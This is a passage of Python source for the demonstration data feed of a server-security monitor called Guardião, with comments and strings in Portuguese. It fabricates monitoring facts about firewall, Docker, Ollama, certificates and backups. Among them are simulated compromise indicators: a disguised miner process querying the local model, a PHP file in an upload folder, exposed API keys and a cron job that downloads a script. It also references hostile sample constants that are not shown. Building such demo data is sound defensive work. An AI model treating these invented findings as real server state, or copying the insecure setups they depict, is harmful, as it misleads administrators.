            "pid": p(comm, nome)[0] if p(comm, nome) else None, "usuario": usuario})
            for nome, comm, usuario in servicos])

        f["firewall"] = _bloco(q_media, [_item("firewall", {
            "ufw_instalado": True, "ufw_ativo": True, "ufw_entrada": "deny", "ufw_saida": "allow", "ufw_registro": True,
            "ufw_ipv6": True, "nft_disponivel": True, "tabelas": ["inet guardiao", "ip filter", "ip6 filter", "ip nat"],
            "entrada_padrao": "descarta"})])
        f["tabela_guardiao"] = _bloco(q, [_item("tabela_guardiao", {
            "presente": True, "cadeias": ["entrada", "saida"], "conjuntos": ["admins4", "banidos4", "portas_ssh"],
            "regras": 22, "elementos": {"banidos4": len(valendo), "admins4": 1}})])
        f["nft_elemento"] = _bloco(q, [_item(f"banidos4/{v['alvo']['ip']}", {
            "conjunto": "banidos4", "elemento": v["alvo"]["ip"], "prazo_s": 3600, "restante_s": v["_restante"]})
            for v in valendo])

        f["docker"] = _bloco(q_lenta, [_item("docker", {
            "estado": "ok", "versao": "27.3.1", "conteineres": 6, "soquete_modo": "0660", "soquete_gid": 999,
            "api_tcp": False})])
        conteineres = (("loja-web", "nginx:1.27-alpine", ["0.0.0.0:8080->80/tcp"], False),
                       ("loja-app", "node:22-alpine", [], False), ("loja-fila", "redis:7-alpine", [], False),
                       ("monitor", "exemplo/monitor:2.1", [], True), ("relatorios", "python:3.12-slim", [], False),
                       ("backup-agente", "restic/restic:0.17.3", [], False))
        f["conteiner"] = _bloco(q_lenta, [_item(_hex(s, 64, "ct", nome)[:12], {
            "id": _hex(s, 64, "ct", nome), "nome": nome, "imagem": imagem, "rodando": nome != "relatorios",
            "privilegiado": False, "capacidades": [], "modo_pid": "", "modo_rede": "bridge",
            "montagens": ["/var/run/docker.sock:/var/run/docker.sock"] if sock else [], "docker_sock": sock,
            "publicadas": publicadas, "opcoes_seguranca": [] if sock else ["no-new-privileges"],
            "usuario": "" if sock else "1000", "somente_leitura": not sock, "criado_em": _iso(self.inicio - 864000)})
            for nome, imagem, publicadas, sock in conteineres])

        f["ollama"] = _bloco(q_lenta, [_item("ollama", {
            "instalado": True, "ativo": True, "responde": True, "versao": "0.5.7", "enderecos": ["127.0.0.1"],
            "porta": 11434, "alcance": "loopback", "uid": 998, "unidade": "ollama.service",
            "variaveis": {"OLLAMA_HOST": "(omitido)", "OLLAMA_NUM_PARALLEL": "(omitido)"},
            "exe": "/usr/local/bin/ollama", "exe_sha256": _hex(s, 64, "ollama")})])
        f["ollama_modelo"] = _bloco(q_lenta, [
            _item("qwen3:4b", {"nome": "qwen3:4b", "digest": _hex(s, 64, "qwen"), "tamanho": 2620000000,
                               "carregado": True, "modificado_em": _iso(self.inicio - 900000)}),
            _item("nomic-embed-text:latest", {"nome": "nomic-embed-text:latest", "digest": _hex(s, 64, "nomic"),
                                              "tamanho": 274000000, "carregado": False, "modificado_em": None})])

        # IA no servidor: o guardião usa o Ollama; o minerador aparece de vez em quando falando com ele
        clientes = [(812, "/usr/bin/python3.12", 0, "guardiao.service", 1)]
        if (passos // 30) % 3 == 0:
            clientes.append((40211, "/tmp/.cache/kworkerd", 33, None, 2 + _num(s, "cia", passos // 30) % 4))
        f["cliente_ia"] = _bloco(q, [_item(f"{pid}-{1000 + pid * 3}", {
            "pid": pid, "inicio": 1000 + pid * 3, "exe": exe, "uid": uid, "unidade": unidade, "porta": 11434,
            "conexoes": conexoes}) for pid, exe, uid, unidade, conexoes in clientes])
        agentes = (("/home/deploy/projeto/CLAUDE.md", "regras", 1000, "0644", 3, True, False, False, True),
                   ("/home/deploy/.claude/settings.json", "config", 1000, "0600", 0, False, False, False, False))
        f["arquivo_agente"] = _bloco(q_lenta, [_item(caminho, {
            "caminho": caminho, "classe": classe, "uid": uid, "modo": modo, "tamanho": 1840,
            "sha256": _hex(s, 64, "agente", caminho), "modificado_em": _iso(self.inicio - 7200),
            "invisiveis": invisiveis, "comando_de_rede": rede, "pula_confirmacoes": pula, "url_base_fora": url,
            "executa": executa, "em_site": False})
            for caminho, classe, uid, modo, invisiveis, rede, pula, url, executa in agentes])
        chaves = (("/var/www/loja/.env", ["openai"], 33, "0644", True, True),
                  ("/home/deploy/.bashrc", ["anthropic"], 1000, "0600", False, False))
        f["chave_ia"] = _bloco(q_lenta, [_item(caminho, {
            "caminho": caminho, "familias": familias, "quantas": 1, "uid": uid, "modo": modo,
            "legivel_por_outros": legivel, "exposta_na_web": exposta})
            for caminho, familias, uid, modo, exposta, legivel in chaves])

        certs = (("loja.example.com", 61), ("blog.example.com", 9), ("api.example.net", 83))
        f["certificado"] = _bloco(q_lenta, [_item(f"/etc/letsencrypt/live/{nome}/fullchain.pem", {
            "caminho": f"/etc/letsencrypt/live/{nome}/fullchain.pem", "sujeito": f"CN={nome}",
            "emissor": "C=US, O=Exemplo CA, CN=E9", "nomes": [nome, "www." + nome],
            "inicio": _iso(self.inicio + dias * 86400 - 90 * 86400), "fim": _iso(self.inicio + dias * 86400),
            "dias_restantes": (self.inicio + dias * 86400 - gerado) // 86400, "autoassinado": False,
            "chave_caminho": f"/etc/letsencrypt/live/{nome}/privkey.pem", "chave_modo": "0600"})
            for nome, dias in certs])

        f["backup"] = _bloco(q_lenta, [_item("backup", {
            "estado": "ok", "ferramenta": "restic", "ultimo": _iso(self.inicio - 7 * 3600),
            "idade_h": 7 + max(0, gerado - self.inicio) // 3600, "copias": 30, "remoto": True})])
        f["pacotes"] = _bloco(q_lenta, [_item("pacotes", {
            "pendentes": 11, "pendentes_seguranca": 4,
            "lista_seguranca": ["openssl", "libssl3t64", "curl", "libcurl4t64"],
            "automaticas_instaladas": True, "automaticas_ligadas": True, "idade_lista_h": 3, "reinicio_pendente": False,
            "needrestart": True, "kernel_pendente": False, "servicos_pendentes": ["php8.3-fpm.service"]})])
        protecoes = (("apparmor", True, True, "apparmor.service"), ("auditd", True, True, "auditd.service"),
                     ("crowdsec", False, False, None), ("fail2ban", True, True, "fail2ban.service"),
                     ("unattended_upgrades", True, True, "unattended-upgrades.service"),
                     ("journald", True, True, "systemd-journald.service"), ("cron", True, True, "cron.service"),
                     ("logrotate", True, True, "logrotate.timer"),
                     ("sincronia_relogio", True, True, "systemd-timesyncd.service"))
        f["protecao"] = _bloco(q_media, [_item(nome, {
            "nome": nome, "instalada": inst, "ativa": ativa, "habilitada": ativa if inst else None, "unidade": unidade})
            for nome, inst, ativa, unidade in protecoes])

        f["redis"] = _bloco(q_lenta, [_item("127.0.0.1/6379", {"endereco": "127.0.0.1", "porta": 6379,
                                                                 "responde": True, "exige_senha": True})])
        regras = (("local", "all", "postgres", None, None, "peer", False, False),
                  ("host", "loja", "loja", "127.0.0.1/32", None, "scram-sha-256", False, True))
        f["pg_hba_regra"] = _bloco(q_lenta, [_item(modelos.chave_de(*r), {
            "tipo": r[0], "banco": r[1], "usuario": r[2], "endereco": r[3], "mascara": r[4], "metodo": r[5],
            "confia": r[6], "de_rede": r[7]}) for r in regras])
        mysql = (("root", "localhost", "unix_socket", False, False), ("loja", "localhost", "mysql_native_password",
                                                                       False, False),
                 ("relatorio", "%", "mysql_native_password", False, True))
        f["mysql_conta"] = _bloco(q_lenta, [_item(modelos.chave_de(u, h), {
            "usuario": u, "host": h, "plugin": pl, "sem_senha": sem, "qualquer_host": qq})
            for u, h, pl, sem, qq in mysql])

        f["auditd"] = _bloco(q_lenta, [_item("auditd", {
            "estado": "ok", "versao": "3.1.2", "habilitado": 1, "regras": 42, "regras_guardiao": 18,
            "chaves": ["guardiao_isca", "guardiao_exec_web", "guardiao_sensivel"], "perdidos": 0})])
        f["crowdsec"] = _bloco(q_lenta, [_item("crowdsec", {
            "estado": "ausente", "versao": None, "bloqueadores": [], "bloqueador_ativo": None, "decisoes": None,
            "alertas_1h": None, "permitidos": None})])
        f["fail2ban"] = _bloco(q_lenta, [_item("fail2ban", {"estado": "ok", "versao": "1.0.2", "jaulas": ["sshd"]})])
        f["fail2ban_jaula"] = _bloco(q_lenta, [_item("sshd", {
            "nome": "sshd", "falhas_atuais": 3 + _num(s, "f2b", passos // 90) % 9, "falhas_total": 4120,
            "banidos_atuais": 1, "banidos_total": 318, "ips": ["198.51.100.23"]})])
        f["lynis"] = _bloco(q_lenta, [_item("lynis", {
            "estado": "ok", "versao": "3.1.1", "executado_em": _iso(self.inicio - 5 * 3600), "indice": 71,
            "avisos": 2, "sugestoes": 38, "testes": 262})])
        f["wp_site"] = _bloco(q_lenta, [_item("/var/www/loja", {
            "caminho": "/var/www/loja", "usuario": "www-data", "verificado": True, "erro": None, "versao": "6.7.1",
            "nucleo_ok": True, "alterados": 0, "estranhos": 1, "plugins": 14, "plugins_desatualizados": 3,
            "plugins_alterados": 0, "plugins_sem_soma": 2})])
        caminho = higiene.caminho_seguro(PASTA_UPLOAD + ARQUIVO_HOSTIL)
        f["upload_suspeito"] = _bloco(q_media, [_item(caminho, {
            "pasta": higiene.caminho_seguro(PASTA_UPLOAD.rstrip("/")), "caminho": caminho, "nome": ARQUIVO_HOSTIL,
            "classe": "php", "executavel": False, "tamanho": 5321, "uid": 33, "modo": "0644",
            "modificado_em": _iso(self.inicio - 4000), "sha256": _hex(s, 64, "upload")}, ("nome",))])
        return f

    # -- séries --------------------------------------------------------------------------
    def _series(self, gerado: int) -> dict:
        fim = gerado - gerado % 60
        minuto_fim = fim // 60
        dados = {nome: [] for nome in contrato.SERIES}
        for m in range(minuto_fim - contrato.MAX_PONTOS_SERIE + 1, minuto_fim + 1):
            b = hashlib.sha256(f"{self.semente}/serie/{m}".encode()).digest()
            hora = ((m // 60) - 3) % 24 + (m % 60) / 60  # hora de Brasília
            noite = 0.5 + 0.5 * math.cos((hora - 4) / 24 * 2 * math.pi)  # pico às 4 h da manhã
            dia = 0.5 + 0.5 * math.cos((hora - 15) / 24 * 2 * math.pi)   # pico às 15 h
            falhas = int(1 + 9 * noite + b[0] % 4)
            eventos = 1 if b[2] < 12 else 0
            graves = 1 if eventos and b[3] < 60 else 0
            acoes = eventos + (1 if b[4] < 6 else 0)
            dados["ssh_falhas"].append(falhas)
            dados["ssh_entradas"].append(1 if b[1] < int(4 + 10 * dia) and b[5] < 40 else 0)
            dados["eventos"].append(eventos)
            dados["eventos_graves"].append(graves)
            dados["acoes"].append(acoes)
            dados["bloqueios"].append(1 if acoes and b[6] < 128 else 0)
            dados["web_erros"].append(int(2 + 12 * dia + b[7] % 6))
            dados["perguntas_cerebro"].append(1 if b[8] < 8 else 0)
        return {"passo_s": contrato.PASSO_SERIE_S, "fim": _iso(fim), "dados": dados}

    # -- checklist, base, noturna ----------------------------------------------------------
    _ENCONTRADO_FALHOU = {
        "ATU": "4 atualizações de segurança pendentes", "SSH": "opção fora do recomendado", "FW": "regra fraca",
        "POR": "porta 8080 aberta para todos", "CON": "conta com shell de login", "ARQ": "permissão larga demais",
        "KER": "valor fora do recomendado", "LOG": "retenção curta", "INT": "CrowdSec ausente",
        "PER": "agendamento baixa script da internet", "WEB": "PHP em pasta de upload",
        "DOC": "contêiner com docker.sock", "TLS": "certificado vence em 9 dias", "BKP": "backup sem teste de volta",
        "GUA": "ensaio do firewall não feito"}

    def _checklist(self) -> dict:
        ordem = sorted(self._verificacoes, key=lambda v: hashlib.sha256(("ck/" + v["id"]).encode()).hexdigest())
        vereditos = {}
        for n, v in enumerate(ordem):
            vereditos[v["id"]] = "erro" if n < 4 else "nao_se_aplica" if n < 12 else "falhou" if n < 40 else "passou"
        resultados = []
        resumo = {"passou": 0, "falhou": 0, "nao_se_aplica": 0, "erro": 0}
        for v in self._verificacoes:
            veredito = vereditos[v["id"]]
            resumo[veredito] += 1
            categoria = str(v.get("categoria", ""))
            encontrado = {"passou": "de acordo", "nao_se_aplica": "não existe neste servidor",
                          "erro": "não consegui ler"}.get(veredito) or self._ENCONTRADO_FALHOU.get(categoria, "fora")
            gravidade = v.get("gravidade") if v.get("gravidade") in modelos.GRAVIDADES else "media"
            resultados.append({"id": v["id"], "veredito": veredito, "gravidade": gravidade, "encontrado": encontrado,
                               "esperado": higiene.limpar(v.get("titulo", ""), 120),
                               "detalhe": "ferramenta ausente" if veredito == "erro" else ""})
        quando = self.inicio - self.inicio % 3600 - 3 * 3600
        return {"quando": _iso(quando), "resumo": resumo, "resultados": resultados}

    def _noturna(self, gerado: int) -> dict:
        dia = gerado - gerado % 86400 + 6 * 3600 + 31 * 60  # 3h31 em Brasília
        if dia > gerado:
            dia -= 86400
        return {"quando": _iso(dia), "erros": {"yarax": "ferramenta ausente"}}

    # -- pedidos -------------------------------------------------------------------------
    def _limpar_pedidos(self, agora: int) -> None:
        for id_ in [i for i, p in self._pedidos.items() if agora - p["criado"] > contrato.VALIDADE_RESPOSTA_S]:
            del self._pedidos[id_]
        while len(self._pedidos) > contrato.MAX_RESPOSTAS:
            del self._pedidos[next(iter(self._pedidos))]

    def _aguardando(self, pedido: dict, agora: int) -> bool:
        return (pedido["comando"] in contrato.COMANDOS_COM_CONFIRMACAO and not pedido["recusado"]
                and pedido["cancelado"] is None and agora - pedido["criado"] < ESPERA_CONFIRMACAO_S)

    @staticmethod
    def _mudancas(comando: str, argumentos: dict) -> list:
        def arg(nome):
            return higiene.limpar(argumentos.get(nome, ""), 60)
        textos = {"desbloquear": f"Desbloquear o IP {arg('ip')}", "modo": f"Mudar o modo para {arg('modo')}",
                  "isolar": f"Isolar o servidor por {arg('minutos')} minutos",
                  "desfazer": f"Desfazer a ação {arg('id')}",
                  "config_aplicar": "Aplicar o config novo", "aprovar_base": "Aprovar a linha de base proposta",
                  "parar": "Parar o Guardião", "soltar_tudo": "Soltar todos os bloqueios"}
        return ["(demonstração) " + textos.get(comando, comando)]

    def _pendencias(self, agora: int) -> list:
        saida = []
        for id_, p in self._pedidos.items():
            if self._aguardando(p, agora):
                saida.append({"tipo": p["comando"], "id_pedido": id_, "criada_em": _iso(p["criado"]),
                              "expira_em": _iso(p["criado"] + contrato.VALIDADE_CONFIRMACAO_S),
                              "mudancas": p["mudancas"]})
        return saida[-1:]

    # -- a interface de fonte ------------------------------------------------------------
    def instantaneo(self) -> tuple:
        """(dict, idade_s): o instantâneo publicado no último passo de 10 s."""
        agora = self._agora()
        self._limpar_pedidos(agora)
        passos = self._passos(agora)
        gerado = self.inicio + passos * PASSO_S
        partida = self.inicio - 6 * 3600
        eventos = self._eventos(gerado, partida)
        acoes = self._acoes(gerado, eventos)
        valendo = self._bloqueios(gerado)
        fatos = self._fatos(gerado, passos, valendo)
        for v in valendo:
            del v["_restante"]
        limite = _iso(gerado - 86400)
        eventos_24h = {g: 0 for g in modelos.GRAVIDADES}
        for e in eventos:
            if e["quando"] >= limite:
                eventos_24h[e["gravidade"]] += 1
        acoes_24h = {r: 0 for r in ("faria", "feito", "negado", "falhou", "desfeito", "expirado")}
        for a in acoes:
            if a["ts"] >= limite and a["registro"] in acoes_24h:
                acoes_24h[a["registro"]] += 1
        numero = CICLO_INICIAL + passos
        cadencias = ["rapida"] + (["media"] if numero % 6 == 0 else []) + (["lenta"] if numero % 90 == 0 else [])
        d = {
            "versao": contrato.VERSAO_INSTANTANEO,
            "gerado_em": _iso(gerado),
            "sequencia": SEQUENCIA_INICIAL + passos,
            "guardiao": {
                "versao": "1.2.0", "modo": "observar", "modo_guardado": "observar", "parado": False,
                "falta_para_proteger": ["ensaio feito"],
                "disjuntor": {"aberto": False, "desde": None, "motivo": ""},
                "linha_de_base": {"aprovada_em": _iso(self.inicio - 30 * 3600), "ha_proposta": False},
                "telegram": {"configurado": True, "testado_em": _iso(self.inicio - 29 * 3600)},
                "ensaio_feito_em": None, "partida_em": _iso(partida),
                "ciclo": {"numero": numero, "inicio": _iso(gerado - 1),
                          "duracao_ms": 250 + _num(self.semente, "dur", passos) % 400, "cadencias": cadencias,
                          "falhas": {}},
                "proprio": {"pid": 812, "rss_kb": 60000 + _num(self.semente, "rss", passos) % 4000,
                            "cpu_s": round(300 + passos * 0.12, 1)}},
            "cerebro": {
                "ligado": True, "disponivel": True, "motivo": "", "modelo": "qwen3:4b",
                "avaliado_em": _iso(self.inicio - 2 * 86400), "liberadas": ["P-00"], "fila": 0,
                "usado_na_hora": _num(self.semente, "uso", passos // 360) % 9, "orcamento_hora": 120,
                "contas": {"perguntas": 14 + passos // 60, "validas": 13 + passos // 60, "invalidas": 1, "cache": 3}},
            "contagens": {"eventos_24h": eventos_24h, "acoes_24h": acoes_24h, "valendo": len(valendo),
                          "bloqueios": sum(1 for v in valendo if v["tipo"] == "bloquear_ip"), "aguardando_cerebro": 0},
            "eventos": eventos,
            "acoes": acoes,
            "valendo": valendo,
            "fatos": fatos,
            "erros_de_coleta": {"yarax": "ferramenta ausente"},
            "series": self._series(gerado),
            "checklist": self._checklist(),
            "base": {"aprovada_em": _iso(self.inicio - 30 * 3600),
                     "contagem": {"escuta": 11, "usuario": 6, "chave_autorizada": 3, "agendamento": 13, "conteiner": 6},
                     "diferencas": {"total": 2, "por_tipo": {"escuta": 1, "agendamento": 1}}},
            "noturna": self._noturna(gerado),
            "config": json.loads(json.dumps(self._config)),
            "config_sha": self._config_sha,
            "pendencias": self._pendencias(agora),
            "ia": self._ia(fatos),
        }
        return d, float(max(0, agora - gerado))

    def _ia(self, fatos: dict) -> dict:
        """O bloco "ia" tirado dos fatos de mentira, pela mesma função que o vigia usa."""
        from guardiao.painel import instantaneo  # import tardio: o processo do painel só precisa dele aqui
        por_tipo = {tipo: {"quando": bloco["quando"], "itens": [i["dados"] for i in bloco["itens"]]}
                    for tipo, bloco in fatos.items()}
        return instantaneo.bloco_ia(por_tipo, self._config)

    def config(self) -> dict:
        """{"config": ..., "config_sha": ...} da demonstração."""
        return {"config": json.loads(json.dumps(self._config)), "config_sha": self._config_sha}

    def deixar(self, comando: str, argumentos: dict) -> str:
        """Guarda o pedido em memória (nada vai ao disco) e devolve o id. Erro: ErroDeTroca."""
        if not isinstance(comando, str) or comando not in contrato.COMANDOS_DO_PAINEL:
            raise ErroDeTroca("comando fora do contrato")
        agora = self._agora()
        pedido = {"id": self.sorteio(16).hex(), "comando": comando, "argumentos": argumentos, "quando": _iso(agora)}
        if not contrato.pedido_valido(pedido):
            raise ErroDeTroca("pedido fora do contrato")
        try:
            tamanho = len(json.dumps(pedido, ensure_ascii=False).encode("utf-8"))
        except (TypeError, ValueError):
            raise ErroDeTroca("pedido fora do contrato") from None
        if tamanho > contrato.MAX_PEDIDO:
            raise ErroDeTroca("pedido acima do limite")
        self._limpar_pedidos(agora)
        recusado = comando in contrato.COMANDOS_COM_CONFIRMACAO and any(
            self._aguardando(p, agora) for p in self._pedidos.values())
        if comando == "cancelar_pendencia":
            for p in self._pedidos.values():
                if self._aguardando(p, agora):
                    p["cancelado"] = agora
        self._pedidos[pedido["id"]] = {"comando": comando, "criado": agora, "recusado": recusado, "cancelado": None,
                                       "mudancas": self._mudancas(comando, argumentos)}
        self._limpar_pedidos(agora)
        return pedido["id"]

    def _resposta(self, id_: str, p: dict, agora: int):
        idade = agora - p["criado"]
        comando = p["comando"]
        if p["recusado"]:
            estado, texto, quando = "recusado", TEXTO_OUTRA_PENDENCIA, p["criado"]
        elif p["cancelado"] is not None:
            estado, texto, quando = "recusado", TEXTO_CANCELADO, p["cancelado"]
        elif comando in contrato.COMANDOS_COM_CONFIRMACAO:
            if idade < ESPERA_CONFIRMACAO_S:
                estado, texto, quando = "aguardando_confirmacao", TEXTO_AGUARDANDO, p["criado"]
            else:
                estado, texto, quando = "atendido", TEXTO_FEITO, p["criado"] + ESPERA_CONFIRMACAO_S
        elif comando == "explicar":
            if idade < ESPERA_EXPLICAR_S:
                return None
            estado, texto, quando = "atendido", TEXTO_EXPLICAR, p["criado"] + ESPERA_EXPLICAR_S
        else:
            if idade < ESPERA_DIRETO_S:
                return None
            estado, texto, quando = "atendido", TEXTO_FEITO, p["criado"] + ESPERA_DIRETO_S
        return {"id": id_, "comando": comando, "quando": _iso(quando), "estado": estado, "texto": texto}

    def respostas(self, ids) -> list:
        """As respostas que já existem para esses ids, no formato do contrato."""
        agora = self._agora()
        self._limpar_pedidos(agora)
        achadas = []
        for id_ in ids:
            if not isinstance(id_, str) or id_ not in self._pedidos:
                continue
            resposta = self._resposta(id_, self._pedidos[id_], agora)
            if resposta is not None and contrato.resposta_valida(resposta):
                achadas.append(resposta)
        return achadas

    def vitais_brutos(self):
        """Sem sinais vitais inventados: os de verdade vêm do /proc da máquina onde a demonstração roda."""
        return None


__all__ = ["FonteDemonstracao", "CMD_HOSTIL", "USUARIO_HOSTIL", "ARQUIVO_HOSTIL"]
